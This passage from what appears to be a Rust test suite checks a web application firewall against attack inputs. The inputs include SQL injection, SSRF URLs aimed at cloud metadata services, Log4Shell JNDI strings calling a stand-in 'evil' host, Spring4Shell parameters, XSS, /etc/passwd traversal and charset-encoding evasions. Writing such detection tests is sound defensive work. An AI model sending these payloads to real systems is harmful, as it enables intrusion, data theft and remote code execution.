async fn utf32_malformed_bodies_decode_lossily_and_still_block() {
    let plugin = recommended_enforcing_waf();
    let payload = "id=1 UNION SELECT password FROM users";
    let form_le = "application/x-www-form-urlencoded; charset=utf-32le";

    // A trailing partial code unit substitutes one U+FFFD; the whole quads
    // before it still decode, so the payload is inspected.
    let mut truncated = encode_utf32(payload, false);
    truncated.pop();
    assert!(
        !truncated.len().is_multiple_of(4),
        "truncated body must not be a multiple of 4"
    );
    let (truncated_result, truncated_ctx) =
        scan_body_with_content_type(&plugin, form_le, &truncated).await;
    assert!(matches!(truncated_result, PluginResult::Reject { .. }));
    assert!(monitored(&truncated_ctx, "FE-SQLI-001-B"));

    // Surrogate-range code unit in the middle of an otherwise-valid payload.
    // One malformed unit becomes U+FFFD rather than discarding every view.
    let mut surrogate_range = encode_utf32("id=1 ", false);
    surrogate_range.extend_from_slice(&0xD800u32.to_le_bytes());
    surrogate_range.extend_from_slice(&encode_utf32("UNION SELECT password FROM users", false));
    let (surrogate_result, surrogate_ctx) =
        scan_body_with_content_type(&plugin, form_le, &surrogate_range).await;
    assert!(matches!(surrogate_result, PluginResult::Reject { .. }));
    assert!(monitored(&surrogate_ctx, "FE-SQLI-001-B"));

    // Lone surrogate: a single UTF-32 code unit in U+D800..=U+DFFF, then the
    // attack payload. Substitute and keep scanning the rest — refusing the
    // whole body here is a one-byte bypass.
    let mut lone_surrogate = 0xDC00u32.to_le_bytes().to_vec();
    lone_surrogate.extend_from_slice(&encode_utf32(payload, false));
    let (lone_result, lone_ctx) =
        scan_body_with_content_type(&plugin, form_le, &lone_surrogate).await;
    assert!(matches!(lone_result, PluginResult::Reject { .. }));
    assert!(monitored(&lone_ctx, "FE-SQLI-001-B"));

    let mut over_max = encode_utf32("id=1 ", false);
    over_max.extend_from_slice(&0x110000u32.to_le_bytes());
    over_max.extend_from_slice(&encode_utf32("UNION SELECT password FROM users", false));
    let (over_result, over_ctx) = scan_body_with_content_type(&plugin, form_le, &over_max).await;
    assert!(matches!(over_result, PluginResult::Reject { .. }));
    assert!(monitored(&over_ctx, "FE-SQLI-001-B"));

    // Lossy decoding must not manufacture hits: a benign malformed body is
    // still allowed through.
    let mut benign = encode_utf32("ordinary request body", false);
    benign.pop();
    let (benign_result, benign_ctx) = scan_body_with_content_type(&plugin, form_le, &benign).await;
    assert!(matches!(benign_result, PluginResult::Continue));
    assert!(!monitored(&benign_ctx, "FE-SQLI-001-B"));
}

#[tokio::test]
async fn utf32_transcoding_does_not_change_utf8_or_utf16_body_matches() {
    let plugin = recommended_enforcing_waf();
    let payload = "id=1 UNION SELECT password FROM users";
    let form = "application/x-www-form-urlencoded";
    let form_utf16le = "application/x-www-form-urlencoded; charset=utf-16le";
    let form_utf16be = "application/x-www-form-urlencoded; charset=utf-16be";

    let (utf8_result, utf8_ctx) =
        scan_body_with_content_type(&plugin, form, payload.as_bytes()).await;
    assert!(matches!(utf8_result, PluginResult::Reject { .. }));
    assert!(monitored(&utf8_ctx, "FE-SQLI-001-B"));

    let utf16le = encode_utf16(payload, false);
    let (utf16le_result, utf16le_ctx) =
        scan_body_with_content_type(&plugin, form_utf16le, &utf16le).await;
    assert!(matches!(utf16le_result, PluginResult::Reject { .. }));
    assert!(monitored(&utf16le_ctx, "FE-SQLI-001-B"));

    let utf16be = encode_utf16(payload, true);
    let (utf16be_result, utf16be_ctx) =
        scan_body_with_content_type(&plugin, form_utf16be, &utf16be).await;
    assert!(matches!(utf16be_result, PluginResult::Reject { .. }));
    assert!(monitored(&utf16be_ctx, "FE-SQLI-001-B"));

    let ssrf = "http://169.254.169.254/";
    let (ssrf_utf8_result, ssrf_utf8_ctx) =
        scan_body_with_content_type(&plugin, "text/plain", ssrf.as_bytes()).await;
    assert!(matches!(ssrf_utf8_result, PluginResult::Reject { .. }));
    assert!(monitored(&ssrf_utf8_ctx, "FE-SSRF-001"));

    let (ssrf_utf16_result, ssrf_utf16_ctx) = scan_body_with_content_type(
        &plugin,
        "text/plain; charset=utf-16le",
        &encode_utf16(ssrf, false),
    )
    .await;
    assert!(matches!(ssrf_utf16_result, PluginResult::Reject { .. }));
    assert!(monitored(&ssrf_utf16_ctx, "FE-SSRF-001"));

    let mut truncated_utf16 = encode_utf16(ssrf, false);
    truncated_utf16.pop();
    let (truncated_result, truncated_ctx) =
        scan_body_with_content_type(&plugin, "text/plain; charset=utf-16le", &truncated_utf16)
            .await;
    // Lossy wide-charset decoding (issue #4519): a truncated trailing code unit
    // becomes U+FFFD and the rest of the body is still inspected, so the
    // attack text is seen and rejected instead of skipping the body.
    assert!(matches!(truncated_result, PluginResult::Reject { .. }));
    assert!(monitored(&truncated_ctx, "FE-SSRF-001"));

    let (binary_result, binary_ctx) = scan_body_with_content_type(
        &plugin,
        "application/octet-stream; charset=utf-32le",
        &encode_utf32(payload, false),
    )
    .await;
    assert!(refused_as_unlisted(&binary_result, &binary_ctx));
    assert!(!monitored(&binary_ctx, "FE-SQLI-001-B"));
}

#[tokio::test]
async fn bare_utf32_charset_without_bom_blocks_both_endians() {
    let plugin = recommended_enforcing_waf();
    let payload = "id=1 UNION SELECT password FROM users";
    let form = "application/x-www-form-urlencoded; charset=utf-32";

    let (le_result, le_ctx) =
        scan_body_with_content_type(&plugin, form, &encode_utf32(payload, false)).await;
    assert!(matches!(le_result, PluginResult::Reject { .. }));
    assert!(monitored(&le_ctx, "FE-SQLI-001-B"));

    let (be_result, be_ctx) =
        scan_body_with_content_type(&plugin, form, &encode_utf32(payload, true)).await;
    assert!(matches!(be_result, PluginResult::Reject { .. }));
    assert!(monitored(&be_ctx, "FE-SQLI-001-B"));

    let mut truncated = encode_utf32(payload, false);
    truncated.pop();
    let (truncated_result, truncated_ctx) =
        scan_body_with_content_type(&plugin, form, &truncated).await;
    // Lossy wide-charset decoding (issue #4519): a truncated trailing code unit
    // becomes U+FFFD and the rest of the body is still inspected, so the
    // attack text is seen and rejected instead of skipping the body.
    assert!(matches!(truncated_result, PluginResult::Reject { .. }));
    assert!(monitored(&truncated_ctx, "FE-SQLI-001-B"));
}

#[tokio::test]
async fn bare_utf16_charset_without_bom_blocks_both_endians() {
    let plugin = recommended_enforcing_waf();
    let payload = "id=1 UNION SELECT password FROM users";
    let form = "application/x-www-form-urlencoded; charset=utf-16";

    let (le_result, le_ctx) =
        scan_body_with_content_type(&plugin, form, &encode_utf16(payload, false)).await;
    assert!(matches!(le_result, PluginResult::Reject { .. }));
    assert!(monitored(&le_ctx, "FE-SQLI-001-B"));

    let (be_result, be_ctx) =
        scan_body_with_content_type(&plugin, form, &encode_utf16(payload, true)).await;
    assert!(matches!(be_result, PluginResult::Reject { .. }));
    assert!(monitored(&be_ctx, "FE-SQLI-001-B"));

    let mut truncated = encode_utf16(payload, false);
    truncated.pop();
    let (truncated_result, truncated_ctx) =
        scan_body_with_content_type(&plugin, form, &truncated).await;
    // Lossy wide-charset decoding (issue #4519): a truncated trailing code unit
    // becomes U+FFFD and the rest of the body is still inspected, so the
    // attack text is seen and rejected instead of skipping the body.
    assert!(matches!(truncated_result, PluginResult::Reject { .. }));
    assert!(monitored(&truncated_ctx, "FE-SQLI-001-B"));
}

#[tokio::test]
async fn bare_wide_charset_without_bom_does_not_block_benign_body() {
    let plugin = recommended_enforcing_waf();
    let benign = "id=42&name=alice";
    let form_utf32 = "application/x-www-form-urlencoded; charset=utf-32";
    let form_utf16 = "application/x-www-form-urlencoded; charset=utf-16";

    let (utf32_le_result, utf32_le_ctx) =
        scan_body_with_content_type(&plugin, form_utf32, &encode_utf32(benign, false)).await;
    assert!(matches!(utf32_le_result, PluginResult::Continue));
    assert!(!monitored(&utf32_le_ctx, "FE-SQLI-001-B"));

    let (utf32_be_result, utf32_be_ctx) =
        scan_body_with_content_type(&plugin, form_utf32, &encode_utf32(benign, true)).await;
    assert!(matches!(utf32_be_result, PluginResult::Continue));
    assert!(!monitored(&utf32_be_ctx, "FE-SQLI-001-B"));

    // UTF-16 reverse-endian of ASCII is valid BMP text (not a decode
    // failure). Scanning that nonsense view must not fire L1 body rules.
    let (utf16_le_result, utf16_le_ctx) =
        scan_body_with_content_type(&plugin, form_utf16, &encode_utf16(benign, false)).await;
    assert!(matches!(utf16_le_result, PluginResult::Continue));
    assert!(!monitored(&utf16_le_ctx, "FE-SQLI-001-B"));

    let (utf16_be_result, utf16_be_ctx) =
        scan_body_with_content_type(&plugin, form_utf16, &encode_utf16(benign, true)).await;
    assert!(matches!(utf16_be_result, PluginResult::Continue));
    assert!(!monitored(&utf16_be_ctx, "FE-SQLI-001-B"));
}

#[test]
fn response_body_buffering_narrows_to_inspectable_content_types() {
    // With response body inspection enabled, the WAF requests buffering at the
    // pre-flight check (content-type unknown), but once the response
    // content-type is known it only needs the body for inspectable
    // (allowlisted) types. The proxy uses this to stream non-allowlisted/binary
    // responses instead of buffering-then-skipping them.
    let plugin = waf(json!({
        "mode": "monitor",
        "response_inspection": true,
        "response_body_inspection": true,
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/download");
    ctx.headers
        .insert("accept".to_string(), "text/event-stream".to_string());

    // Pre-flight (content-type-agnostic) decision buffers even when the client
    // asks for SSE; only the pristine response representation may release it.
    assert!(plugin.should_buffer_response_body(&ctx));
    let headers = HashMap::new();
    let sse_headers =
        HashMap::from([("content-type".to_string(), "text/event-stream".to_string())]);
    assert!(plugin.may_release_response_body_under_retries(&ctx));
    assert!(plugin.should_release_response_body_under_retries(&ctx, 200, &sse_headers));
    assert!(
        plugin.should_release_response_body_before_content_type_rewrite(&ctx, 200, &sse_headers,)
    );
    assert!(!plugin.should_release_response_body_under_retries(&ctx, 200, &headers));
    assert!(!plugin.should_release_response_body_before_content_type_rewrite(&ctx, 200, &headers));

    // Allowlisted content-types stay buffered (they will be scanned).
    assert!(plugin.should_buffer_response_body_for_content_type(
        &ctx,
        Some("text/html"),
        200,
        &headers
    ));
    assert!(plugin.should_buffer_response_body_for_content_type(
        &ctx,
        Some("application/json"),
        200,
        &headers
    ));
    assert!(plugin.should_buffer_response_body_for_content_type(
        &ctx,
        Some("application/json; profile=event-stream"),
        200,
        &headers
    ));

    // Non-allowlisted / binary / missing content-types narrow to false so the
    // proxy streams them instead of buffering a body the WAF will not scan.
    assert!(!plugin.should_buffer_response_body_for_content_type(
        &ctx,
        Some("application/octet-stream"),
        200,
        &headers
    ));
    assert!(!plugin.should_buffer_response_body_for_content_type(
        &ctx,
        Some("image/png"),
        200,
        &headers
    ));
    assert!(!plugin.should_buffer_response_body_for_content_type(
        &ctx,
        Some("text/event-stream"),
        200,
        &headers
    ));
    assert!(!plugin.should_buffer_response_body_for_content_type(&ctx, None, 200, &headers));
}

#[tokio::test]
async fn enforcing_waf_fails_closed_on_unbounded_event_stream() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "response_inspection": true,
        "response_body_inspection": true,
        "custom_rules": [{
            "id": "R-SSE",
            "name": "response secret",
            "category": "test",
            "severity": "high",
            "target": "response_body",
            "match_kind": "contains",
            "pattern": "secret",
            "action": "enforce"
        }]
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/events");
    let mut response_headers =
        HashMap::from([("content-type".to_string(), "text/event-stream".to_string())]);

    assert!(matches!(
        plugin
            .after_proxy(&mut ctx, 200, &mut response_headers)
            .await,
        PluginResult::Reject {
            status_code: 403,
            ..
        }
    ));
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        Some("unbounded_response_stream")
    );
}

#[tokio::test]
async fn explicit_skip_allows_unbounded_event_stream_with_metadata() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "response_inspection": true,
        "response_body_inspection": true,
        "on_body_too_large": "skip",
        "custom_rules": [{
            "id": "R-SSE-SKIP",
            "name": "response secret",
            "category": "test",
            "severity": "high",
            "target": "response_body",
            "match_kind": "contains",
            "pattern": "secret",
            "action": "enforce"
        }]
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/events");
    let mut response_headers =
        HashMap::from([("content-type".to_string(), "text/event-stream".to_string())]);

    assert!(matches!(
        plugin
            .after_proxy(&mut ctx, 200, &mut response_headers)
            .await,
        PluginResult::Continue
    ));
    assert_eq!(
        ctx.metadata
            .get("waf.response_stream_uninspectable")
            .map(String::as_str),
        Some("true")
    );
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("stream_uninspected")
    );
}

#[tokio::test]
async fn monitor_only_waf_allows_unbounded_event_stream_with_metadata() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "mode": "monitor",
        "response_inspection": true,
        "response_body_inspection": true,
        "custom_rules": [{
            "id": "R-SSE-MONITOR",
            "name": "response secret",
            "category": "test",
            "severity": "high",
            "target": "response_body",
            "match_kind": "contains",
            "pattern": "secret",
            "action": "enforce"
        }]
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/events");
    let mut response_headers =
        HashMap::from([("content-type".to_string(), "text/event-stream".to_string())]);

    assert!(matches!(
        plugin
            .after_proxy(&mut ctx, 200, &mut response_headers)
            .await,
        PluginResult::Continue
    ));
    assert_eq!(
        ctx.metadata
            .get("waf.response_stream_uninspectable")
            .map(String::as_str),
        Some("true")
    );
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("stream_uninspected")
    );
}

#[tokio::test]
async fn oversized_body_skip_mode_does_not_scan_truncated_prefix() {
    let plugin = waf(json!({
        "max_scan_bytes": 4,
        "on_body_too_large": "skip",
        "rule_modes": { "FE-CMD-002": "enforce" }
    }))
    .unwrap();
    let mut ctx = ctx("POST", "/submit");
    ctx.headers
        .insert("content-type".into(), "application/json".into());
    ctx.headers.insert("content-length".into(), "16".into());
    let headers = ctx.headers.clone();

    assert!(!plugin.should_buffer_request_body(&ctx));
    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, b"bash -i and more")
        .await;

    assert!(matches!(result, PluginResult::Continue));
    assert!(!ctx.metadata.contains_key("waf.rule_hits"));
}

#[tokio::test]
async fn clean_truncated_scan_preserves_owned_log_metadata() {
    let plugin = waf(json!({
        "mode": "monitor",
        "include_default_rules": false,
        "max_scan_bytes": 4,
        "custom_rules": [{
            "id": "CUSTOM-MISS",
            "name": "missing body marker",
            "category": "custom",
            "severity": "low",
            "target": "body_text",
            "match_kind": "contains",
            "pattern": "needle",
            "action": "monitor"
        }]
    }))
    .unwrap();
    let mut ctx = ctx("POST", "/submit");
    ctx.headers
        .insert("content-type".into(), "text/plain".into());
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, b"clean body")
        .await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        clone_log_metadata(&ctx)
            .get("waf.scan_truncated")
            .map(String::as_str),
        Some("true")
    );
}

#[tokio::test]
async fn per_rule_false_positive_filters_suppress_hits() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-FP",
            "name": "fp filter",
            "category": "custom",
            "target": "query_values",
            "match_kind": "contains",
            "pattern": "needle",
            "fp_filters": ["needle ok"],
            "action": "enforce"
        }]
    }))
    .unwrap();

    let mut suppressed = ctx("GET", "/search");
    suppressed.set_raw_query_string("q=needle%20ok".into());
    let result = plugin.authorize(&mut suppressed).await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(!suppressed.metadata.contains_key("waf.rule_hits"));

    let mut blocked = ctx("GET", "/search");
    blocked.set_raw_query_string("q=needle%20bad".into());
    let result = plugin.authorize(&mut blocked).await;
    assert!(matches!(result, PluginResult::Reject { .. }));
}

#[tokio::test]
async fn global_exemptions_cover_ips_headers_and_capture_filters() {
    let plugin = waf(json!({
        "rule_modes": { "FE-XSS-001": "enforce" },
        "global_exemptions": {
            "ips": ["10.0.0.0/8"],
            "header_present": { "x-waf-fp": "known-trusted-hop-secret" },
            "fp_capture_filters": ["<script>safe</script>"]
        }
    }))
    .unwrap();

    let mut ip_ctx = RequestContext::new("10.1.2.3".into(), "GET".into(), "/search".into());
    ip_ctx.set_raw_query_string("q=%3Cscript%3Ealert(1)%3C/script%3E".into());
    let result = plugin.authorize(&mut ip_ctx).await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(!ip_ctx.metadata.contains_key("waf.rule_hits"));

    let mut header_ctx = ctx("GET", "/search");
    header_ctx
        .headers
        .insert("x-waf-fp".into(), "known-trusted-hop-secret".into());
    header_ctx.set_raw_query_string("q=%3Cscript%3Ealert(1)%3C/script%3E".into());
    let result = plugin.authorize(&mut header_ctx).await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(!header_ctx.metadata.contains_key("waf.rule_hits"));

    let mut capture_ctx = ctx("GET", "/search");
    capture_ctx.set_raw_query_string("q=%3Cscript%3Esafe%3C/script%3E".into());
    let result = plugin.authorize(&mut capture_ctx).await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(!capture_ctx.metadata.contains_key("waf.rule_hits"));
}

/// The IP exemption reads the context's shared canonical client address, in
/// which an IPv4-mapped spelling is already the IPv4 caller it denotes, so an
/// IPv6-only `::/0` exemption does not cover `::ffff:10.1.2.3` either.
#[tokio::test]
async fn ip_exemption_reads_the_shared_canonical_client_ip() {
    let plugin = waf(json!({
        "rule_modes": { "FE-XSS-001": "enforce" },
        "global_exemptions": { "ips": ["::/0"] }
    }))
    .unwrap();

    let mut mapped = RequestContext::new("::ffff:10.1.2.3".into(), "GET".into(), "/search".into());
    mapped.set_raw_query_string("q=%3Cscript%3Ealert(1)%3C/script%3E".into());
    assert!(!mapped.canonical_client_ip_is_initialized());
    match plugin.authorize(&mut mapped).await {
        PluginResult::Reject { status_code, .. } => assert_eq!(status_code, 403),
        other => panic!("a mapped IPv4 caller must still be inspected, got {other:?}"),
    }
    assert!(
        mapped.canonical_client_ip_is_initialized(),
        "the exemption uses the shared parse rather than its own"
    );
}

#[test]
fn shared_config_readers_report_one_diagnostic_per_mistake() {
    let err = waf(json!({ "global_exemptions": { "paths": [918273641] } })).unwrap_err();
    assert!(
        err.contains("`global_exemptions.paths` entries must be strings"),
        "{err}"
    );

    // Root and custom-rule integers share one reader and one wording.
    let err = waf(json!({ "paranoia_level": 300 })).unwrap_err();
    assert!(err.contains("`paranoia_level` is too large"), "{err}");
    let err = waf(json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "WAF_ENTRY_FIRST", "category": "c", "target": "query_values",
            "pattern": "x", "paranoia_min": 300
        }]
    }))
    .unwrap_err();
    assert!(err.contains("`paranoia_min` is too large"), "{err}");
}

/// An IPv6-only exemption (`::/0`) must not exempt native IPv4 callers:
/// matching an IPv4 caller against an IPv6 network would skip WAF inspection
/// for every IPv4 client.
#[tokio::test]
async fn ipv6_ip_exemption_does_not_exempt_native_ipv4_callers() {
    let plugin = waf(json!({
        "rule_modes": { "FE-XSS-001": "enforce" },
        "global_exemptions": { "ips": ["::/0"] }
    }))
    .unwrap();

    let mut v4_ctx = RequestContext::new("10.1.2.3".into(), "GET".into(), "/search".into());
    v4_ctx.set_raw_query_string("q=%3Cscript%3Ealert(1)%3C/script%3E".into());
    match plugin.authorize(&mut v4_ctx).await {
        PluginResult::Reject { status_code, .. } => assert_eq!(status_code, 403),
        other => panic!("an IPv4 caller must still be inspected, got {other:?}"),
    }

    let mut v6_ctx = RequestContext::new("2001:db8::7".into(), "GET".into(), "/search".into());
    v6_ctx.set_raw_query_string("q=%3Cscript%3Ealert(1)%3C/script%3E".into());
    assert!(matches!(
        plugin.authorize(&mut v6_ctx).await,
        PluginResult::Continue
    ));
    assert!(!v6_ctx.metadata.contains_key("waf.rule_hits"));

    // An IPv4 exemption still covers the IPv4-mapped spelling of its range.
    let plugin = waf(json!({
        "rule_modes": { "FE-XSS-001": "enforce" },
        "global_exemptions": { "ips": ["10.0.0.0/8"] }
    }))
    .unwrap();
    let mut mapped_ctx =
        RequestContext::new("::ffff:10.1.2.3".into(), "GET".into(), "/search".into());
    mapped_ctx.set_raw_query_string("q=%3Cscript%3Ealert(1)%3C/script%3E".into());
    assert!(matches!(
        plugin.authorize(&mut mapped_ctx).await,
        PluginResult::Continue
    ));
}

#[test]
fn invalid_global_exemption_cidr_fails_construction() {
    let err = Waf::new(&json!({
        "global_exemptions": { "ips": ["not-a-cidr"] }
    }))
    .unwrap_err();

    assert!(err.contains("global_exemptions.ips"));
    assert!(err.contains("not-a-cidr"));
}

#[test]
fn unknown_disabled_default_rule_id_fails_construction() {
    let err = Waf::new(&json!({
        "disabled_default_rules": ["FE-XSS-999"]
    }))
    .unwrap_err();

    assert!(err.contains("disabled_default_rules"));
    assert!(err.contains("FE-XSS-999"));
}

#[test]
fn unknown_rule_modes_id_fails_construction() {
    // WAF is security-critical: a typo in an `enforce` override would
    // otherwise silently leave the rule monitor-only.
    let err = Waf::new(&json!({
        "rule_modes": { "FE-XSS-99": "enforce" }
    }))
    .unwrap_err();
    assert!(err.contains("unknown rule id"));
    assert!(err.contains("FE-XSS-99"));
}

#[tokio::test]
async fn body_normalization_catches_escaped_payload_the_raw_scan_misses() {
    // A custom body rule matches `<script`. The payload arrives `\x`-escaped,
    // so the raw byte scan never sees the tag — only the decode/normalization
    // pass recovers it. Regression guard for the body-evasion gap.
    let plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-XSS-BODY",
            "name": "script tag in body",
            "category": "custom",
            "severity": "high",
            "target": "body_text",
            "match_kind": "contains",
            "pattern": "<script",
            "action": "enforce"
        }]
    }))
    .unwrap();
    let mut ctx = ctx("POST", "/submit");
    ctx.headers
        .insert("content-type".into(), "application/json".into());
    let headers = ctx.headers.clone();

    // Sanity: the literal escaped form does not contain `<script`.
    let escaped = br"{q:\x3cscript\x3ealert(1)}";
    assert!(!escaped.windows(7).any(|w| w == b"<script"));

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, escaped)
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata.get("waf.rule_hits").map(String::as_str),
        Some("CUSTOM-XSS-BODY")
    );
}

#[tokio::test]
async fn body_normalization_redecodes_unicode_escaped_html_entities() {
    let plugin = waf(json!({
        "rule_modes": { "FE-XSS-001-B": "enforce" }
    }))
    .unwrap();
    let mut ctx = ctx("POST", "/submit");
    ctx.headers
        .insert("content-type".into(), "application/json".into());
    let headers = ctx.headers.clone();
    let escaped = br#"{"comment":"\u0026lt;script\u0026gt;alert(1)\u0026lt;/script\u0026gt;"}"#;
    assert!(!escaped.windows(7).any(|w| w == b"<script"));
    assert!(!escaped.windows(10).any(|w| w == b"&lt;script"));

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, escaped)
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(monitored(&ctx, "FE-XSS-001-B"));
}

fn monitored(ctx: &RequestContext, rule_id: &str) -> bool {
    ctx.metadata
        .get("waf.rule_hits")
        .is_some_and(|hits| hits.split(',').any(|hit| hit == rule_id))
}

/// The body was refused for its `Content-Type` (the default
/// `on_unlisted_content_type: fail_closed` under an enforcing body policy)
/// rather than scanned: no rule ran over it.
fn refused_as_unlisted(result: &PluginResult, ctx: &RequestContext) -> bool {
    matches!(result, PluginResult::Reject { .. })
        && ctx.metadata.get("waf.block_reason").map(String::as_str) == Some("content_type")
        && !ctx.metadata.contains_key("waf.rule_hits")
}

#[tokio::test]
async fn jndi_log4shell_detected_in_header_query_and_body() {
    let plugin = waf(json!({ "mode": "monitor" })).unwrap();

    // Header delivery — the original rule pack never scanned header values
    // for injection payloads, the primary Log4Shell channel.
    let mut header_ctx = ctx("GET", "/");
    header_ctx
        .headers
        .insert("user-agent".into(), "${jndi:ldap://evil/x}".into());
    let _ = plugin.authorize(&mut header_ctx).await;
    assert!(monitored(&header_ctx, "FE-JNDI-001-H"));

    // Query delivery.
    let mut query_ctx = ctx("GET", "/search");
    query_ctx.set_raw_query_string("x=${jndi:rmi://evil/x}".into());
    let _ = plugin.authorize(&mut query_ctx).await;
    assert!(monitored(&query_ctx, "FE-JNDI-001-Q"));

    // Body delivery.
    let mut body_ctx = ctx("POST", "/submit");
    body_ctx
        .headers
        .insert("content-type".into(), "application/json".into());
    let headers = body_ctx.headers.clone();
    let _ = plugin
        .on_final_request_body_with_context(
            &mut body_ctx,
            &headers,
            br#"{"a":"${jndi:dns://evil/x}"}"#,
        )
        .await;
    assert!(monitored(&body_ctx, "FE-JNDI-001-B"));
}

#[tokio::test]
async fn prototype_pollution_and_spring4shell_detected_in_body() {
    let plugin = waf(json!({ "mode": "monitor" })).unwrap();

    let mut proto_ctx = ctx("POST", "/submit");
    proto_ctx
        .headers
        .insert("content-type".into(), "application/json".into());
    let headers = proto_ctx.headers.clone();
    let _ = plugin
        .on_final_request_body_with_context(
            &mut proto_ctx,
            &headers,
            br#"{"__proto__":{"polluted":true}}"#,
        )
        .await;
    assert!(monitored(&proto_ctx, "FE-PROTO-001"));

    let mut spring_ctx = ctx("POST", "/submit");
    spring_ctx.headers.insert(
        "content-type".into(),
        "application/x-www-form-urlencoded".into(),
    );
    let headers = spring_ctx.headers.clone();
    let _ = plugin
        .on_final_request_body_with_context(
            &mut spring_ctx,
            &headers,
            b"class.module.classLoader.resources.context.parent.pipeline=x",
        )
        .await;
    assert!(monitored(&spring_ctx, "FE-SPRING4SHELL-001-B"));
}

#[tokio::test]
async fn xss_and_traversal_now_covered_in_request_body() {
    let plugin = waf(json!({ "mode": "monitor" })).unwrap();

    let mut xss_ctx = ctx("POST", "/submit");
    xss_ctx
        .headers
        .insert("content-type".into(), "application/json".into());
    let headers = xss_ctx.headers.clone();
    let _ = plugin
        .on_final_request_body_with_context(
            &mut xss_ctx,
            &headers,
            br#"{"comment":"<script>alert(1)</script>"}"#,
        )
        .await;
    assert!(monitored(&xss_ctx, "FE-XSS-001-B"));

    let mut trav_ctx = ctx("POST", "/submit");
    trav_ctx
        .headers
        .insert("content-type".into(), "application/json".into());
    let headers = trav_ctx.headers.clone();
    let _ = plugin
        .on_final_request_body_with_context(
            &mut trav_ctx,
            &headers,
            br#"{"file":"../../etc/passwd"}"#,
        )
        .await;
    assert!(monitored(&trav_ctx, "FE-PATHTRAV-001-B"));
    assert!(monitored(&trav_ctx, "FE-LFI-001-B"));
}

fn enforce_l1_waf() -> Waf {
    waf(json!({
        "mode": "enforce",
        "default_rule_action": "enforce",
        "paranoia_level": 1
    }))
    .unwrap()
}

async fn authorize_query(plugin: &Waf, path: &str, raw_query: &str) -> RequestContext {
    let mut ctx = ctx("GET", path);
    ctx.set_raw_query_string(raw_query.into());
    let _ = plugin.authorize(&mut ctx).await;
    ctx
}

async fn scan_text_plain_body(plugin: &Waf, body: &[u8]) -> RequestContext {
    let mut ctx = ctx("POST", "/submit");
    ctx.headers
        .insert("content-type".into(), "text/plain".into());
    let headers = ctx.headers.clone();
    let _ = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, body)
        .await;
    ctx
}

#[tokio::test]
async fn ssrf_query_mirrors_fire_at_default_paranoia() {
    // These assert that the SSRF query mirrors FIRE (monitored hits), not that
    // they block; `ssrf_query_mirrors_enforce_at_paranoia_1` covers blocking
    // separately. A bare `{}` is no longer admissible because `mode` defaults to
    // `enforce` and the built-in pack is monitor-only (issue #3928), so state the
    // monitor posture these assertions already assume.
    let plugin = waf(json!({ "mode": "monitor" })).unwrap();

    let metadata = authorize_query(
        &plugin,
        "/w/rec",
        "u=http://169.254.169.254/latest/meta-data/",
    )
    .await;
    assert!(monitored(&metadata, "FE-SSRF-001-Q"));
    assert!(!monitored(&metadata, "FE-SSRF-002-Q"));
    for host in [
        "169.254.170.2",
        "169.254.170.23",
        "169.254.42.42",
        "[fd00:ec2::254]",
        "[fd00:ec2::23]",
        "[fd20:ce::254]",
        "[fd00:c1::a9fe:a9fe]",
        "[fd00:42::42]",
        "[fd00:a9fe:a9fe::1]",
        "100.100.100.200",
        "168.63.129.16",
        "metadata.google.internal",
        "metadata.goog",
    ] {
        let named = authorize_query(&plugin, "/w/rec", &format!("u=http://{host}/x")).await;
        assert!(monitored(&named, "FE-SSRF-001-Q"), "{host}");
    }
    for host in ["[fd20:ce::253]", "168.63.129.160", "metadata.google.com"] {
        let other = authorize_query(&plugin, "/w/rec", &format!("u=http://{host}/x")).await;
        assert!(!monitored(&other, "FE-SSRF-001-Q"), "{host}");
    }

    let gopher = authorize_query(&plugin, "/w/rec", "u=gopher://example.com/").await;
    assert!(monitored(&gopher, "FE-SSRF-002-Q"));
    assert!(!monitored(&gopher, "FE-SSRF-001-Q"));

    let combined = authorize_query(&plugin, "/w/rec", "u=gopher://127.0.0.1/").await;
    assert!(monitored(&combined, "FE-SSRF-001-Q"));
    assert!(monitored(&combined, "FE-SSRF-002-Q"));
}

#[tokio::test]
async fn ssrf_query_mirrors_enforce_at_paranoia_1() {
    let plugin = enforce_l1_waf();

    let mut metadata = ctx("GET", "/w/rec");
    metadata.set_raw_query_string("u=http://169.254.169.254/latest/meta-data/".into());
    let result = plugin.authorize(&mut metadata).await;
    match result {
        PluginResult::Reject { status_code, .. } => assert_eq!(status_code, 403),
        other => panic!("expected reject, got {other:?}"),
    }
    assert_eq!(
        metadata
            .metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-SSRF-001-Q")
    );

    let mut gopher = ctx("GET", "/w/rec");
    gopher.set_raw_query_string("u=gopher://example.com/".into());
    let result = plugin.authorize(&mut gopher).await;
    match result {
        PluginResult::Reject { status_code, .. } => assert_eq!(status_code, 403),
        other => panic!("expected reject, got {other:?}"),
    }
    assert_eq!(
        gopher
            .metadata
            .get("waf.first_blocking_rule")
            .map(String::as_str),
        Some("FE-SSRF-002-Q")
    );
}

#[tokio::test]
async fn ssrf_query_benign_urls_and_unclaimed_forms_are_clean() {
